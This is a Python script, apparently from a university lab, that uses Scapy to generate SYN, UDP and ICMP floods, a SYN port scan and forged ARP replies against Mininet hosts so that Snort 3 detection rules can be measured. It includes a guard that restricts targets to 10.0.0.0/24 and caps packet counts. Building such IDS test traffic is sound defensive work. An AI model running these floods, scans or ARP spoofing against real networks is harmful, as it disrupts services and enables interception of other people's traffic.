#!/usr/bin/env python3
"""
attacks.py — Scripted test traffic for IDS detection (LAB ONLY).

This module produces the *malicious-looking* half of the demo. Its only purpose
is to give Snort 3 something to detect so we can measure detection rate. Every
technique here is a well-known textbook pattern (the same ones from Homework 3)
and is generated at low, controlled volumes against our own lab hosts.

HARD GUARD: every target must be inside 10.0.0.0/24 (our Mininet lab). The script
exits immediately if asked to touch anything else. Do not remove this guard — the
assignment and the law both require all traffic to stay inside the isolated lab.

Techniques (each maps to a Snort rule in ../snort/local.rules):
    syn_flood   -> many TCP SYNs to one port        (sid 1000001)
    udp_flood   -> many UDP packets to one port      (sid 1000002)
    icmp_flood  -> rapid ICMP echo requests          (sid 1000003)
    port_scan   -> SYN across a range of ports       (sid 1000004)
    arp_spoof   -> forged ARP "is-at" replies         (sid 1000005)

Usage (run on the attacker host inside Mininet):
    python3 attacks.py syn_flood  --target 10.0.0.200 --count 300
    python3 attacks.py port_scan  --target 10.0.0.200
    python3 attacks.py arp_spoof  --target 10.0.0.11 --gateway 10.0.0.1 --count 20
"""

import argparse
import ipaddress
import time

LAB_NET = ipaddress.ip_network("10.0.0.0/24")

# Volume caps so a "flood" is detectable but never wedges the VM. These are
# intentionally small — detection, not disruption, is the point.
MAX_COUNT = 1000


def _check(ip: str):
    if ipaddress.ip_address(ip) not in LAB_NET:
        raise SystemExit(f"refusing: {ip} is outside the lab network {LAB_NET}")


def syn_flood(target, port, count):
    from scapy.all import IP, TCP, RandShort, send
    pkts = [IP(dst=target) / TCP(sport=RandShort(), dport=port, flags="S")
            for _ in range(count)]
    send(pkts, verbose=0)
    print(f"[syn_flood] sent {count} SYNs to {target}:{port}")


def udp_flood(target, port, count):
    from scapy.all import IP, UDP, Raw, send
    pkts = [IP(dst=target) / UDP(dport=port) / Raw(b"x" * 64) for _ in range(count)]
    send(pkts, verbose=0)
    print(f"[udp_flood] sent {count} UDP packets to {target}:{port}")


def icmp_flood(target, count):
    from scapy.all import IP, ICMP, send
    pkts = [IP(dst=target) / ICMP() for _ in range(count)]
    send(pkts, verbose=0)
    print(f"[icmp_flood] sent {count} echo requests to {target}")


def port_scan(target, start, end):
    from scapy.all import IP, TCP, RandShort, send
    ports = list(range(start, end + 1))
    pkts = [IP(dst=target) / TCP(sport=RandShort(), dport=p, flags="S") for p in ports]
    send(pkts, verbose=0)
    print(f"[port_scan] SYN-scanned {target} ports {start}-{end}")


def arp_spoof(victim, gateway, count):
    """Send forged ARP replies telling `victim` that `gateway` is at our MAC.
    Low count, lab-only — this is here so Snort's ARP-spoof rule has something
    to fire on, not to actually sustain a MITM."""
    from scapy.all import ARP, send
    pkt = ARP(op=2, pdst=victim, psrc=gateway)  # psrc spoofed = classic signature
    send([pkt] * count, verbose=0, inter=0.2)
    print(f"[arp_spoof] sent {count} forged ARP replies to {victim} (claiming {gateway})")


def main():
    ap = argparse.ArgumentParser(description="IDS test-traffic generator (lab only)")
    sub = ap.add_subparsers(dest="technique", required=True)

    p = sub.add_parser("syn_flood")
    p.add_argument("--target", required=True); p.add_argument("--port", type=int, default=80)
    p.add_argument("--count", type=int, default=300)

    p = sub.add_parser("udp_flood")
    p.add_argument("--target", required=True); p.add_argument("--port", type=int, default=53)
    p.add_argument("--count", type=int, default=300)

    p = sub.add_parser("icmp_flood")
    p.add_argument("--target", required=True); p.add_argument("--count", type=int, default=300)

    p = sub.add_parser("port_scan")
    p.add_argument("--target", required=True)
    p.add_argument("--start", type=int, default=1); p.add_argument("--end", type=int, default=1024)

    p = sub.add_parser("arp_spoof")
    p.add_argument("--target", required=True); p.add_argument("--gateway", required=True)
    p.add_argument("--count", type=int, default=20)

    args = ap.parse_args()

    # Guard every address we were given.
    for attr in ("target", "gateway"):
        val = getattr(args, attr, None)
        if val:
            _check(val)
    if getattr(args, "count", 0) and args.count > MAX_COUNT:
        raise SystemExit(f"refusing: count {args.count} exceeds lab cap {MAX_COUNT}")

    if args.technique == "syn_flood":
        syn_flood(args.target, args.port, args.count)
    elif args.technique == "udp_flood":
        udp_flood(args.target, args.port, args.count)
    elif args.technique == "icmp_flood":
        icmp_flood(args.target, args.count)
    elif args.technique == "port_scan":
        port_scan(args.target, args.start, args.end)
    elif args.technique == "arp_spoof":
        arp_spoof(args.target, args.gateway, args.count)


if __name__ == "__main__":
    main()
